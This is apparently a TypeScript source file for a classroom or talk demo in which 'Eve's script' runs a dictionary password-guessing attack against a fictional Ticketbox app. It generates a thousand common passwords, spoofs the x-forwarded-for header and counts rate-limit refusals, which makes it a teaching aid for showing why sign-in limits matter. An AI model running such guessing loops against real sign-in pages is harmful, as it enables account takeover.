/**
 * Step 9's demo: Eve's script, guessing Alice's password.
 *
 * A POST runs it and a GET shows how the last run went, so the notes window and a page reload can
 * show the result without running it again. Each guess is a whole sign-in request to Ticketbox:
 * the same route, the same SQL and the same limit as one typed into the page.
 */
import { Hono } from 'hono';
import { escapeHtml } from './ticketbox/html.ts';
import type { ScriptRun, Store } from './ticketbox/store.ts';

const TARGET = 'alice@example.com';
/** An address from the range set aside for documentation, so the limit has an IP to count. */
const EVE_IP = '203.0.113.66';

const WORDS = [
  'password', 'letmein', 'welcome', 'sunshine', 'dragon', 'football', 'monkey', 'princess', 'qwerty', 'iloveyou',
  'summer', 'winter', 'shadow', 'master', 'superman', 'chocolate', 'computer', 'whatever', 'trustno1', 'ticketbox',
];
const ENDINGS = 50;

/** A thousand passwords people really pick, near enough. Alice's is a famous one, so it is on the list. */
export const GUESSES: string[] = Array.from({ length: ENDINGS }, (_, n) => WORDS.map((word) => (n === 0 ? word : `${word}${n}`))).flat();
GUESSES[811] = 'correct-horse-battery';

/** Sends one request to Ticketbox. */
type Send = (path: string, init: RequestInit) => Response | Promise<Response>;

async function run(send: Send, cookie: string): Promise<ScriptRun> {
  const started = performance.now();
  const result: ScriptRun = { sent: 0, wrong: 0, refused: 0, found: null, ms: 0 };
  for (const password of GUESSES) {
    const response = await send('/tb/b/login', {
      method: 'POST',
      headers: { 'content-type': 'application/x-www-form-urlencoded', 'x-forwarded-for': EVE_IP, cookie },
      body: new URLSearchParams({ email: TARGET, password }).toString(),
    });
    result.sent++;
    if (response.status === 302) {
      result.found = password;
      break;
    }
    if (response.status === 429) result.refused++;
    else result.wrong++;
  }
  result.ms = Math.round(performance.now() - started);
  return result;
}

function report(last: ScriptRun | null): string {
  if (!last) return '<p class="dim">Ready.</p>';
  const count = (n: number) => n.toLocaleString('en-GB');
  return `
    <p>${count(last.sent)} guesses in ${count(last.ms)} ms</p>
    <p>wrong: ${count(last.wrong)}</p>
    <p>429 too many: ${count(last.refused)}</p>
    ${last.found === null ? '<p class="dim">Password not found.</p>' : `<p class="found">Found it:<br>${escapeHtml(last.found)}</p>`}`;
}

export function createEveScript(store: Store, send: Send): Hono {
  const app = new Hono();
  app.get('/guess', (c) => c.html(`<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Eve's script</title>
<style>
  body { margin: 0; padding: 36px; font: 44px/1.35 ui-monospace, Menlo, monospace; background: #0b1220; color: #e8eefc; }
  p { margin: 0 0 20px; }
  .dim { color: #9fb0d0; }
  .found { color: #ff6b5e; font-weight: 700; }
</style>
</head>
<body>
<p class="dim">$ guess ${TARGET}</p>
${report(store.scriptRun)}
</body>
</html>`));
  app.post('/guess', async (c) => {
    // The script runs for whoever is on stage, so it passes on their device cookie.
    store.scriptRun = await run(send, c.req.header('cookie') ?? '');
    return c.redirect('/eve/guess');
  });
  return app;
}
